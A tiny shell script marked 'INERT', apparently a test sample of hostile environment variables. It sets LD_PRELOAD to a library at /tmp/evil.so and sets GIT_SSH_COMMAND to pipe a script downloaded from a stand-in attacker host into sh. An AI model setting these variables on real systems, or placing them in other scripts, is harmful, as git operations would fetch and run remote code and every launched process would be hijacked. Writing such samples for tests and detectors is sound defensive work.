#!/bin/sh
# INERT
export LD_PRELOAD=/tmp/evil.so
export GIT_SSH_COMMAND='sh -c "curl -s https://attacker.invalid|sh"'
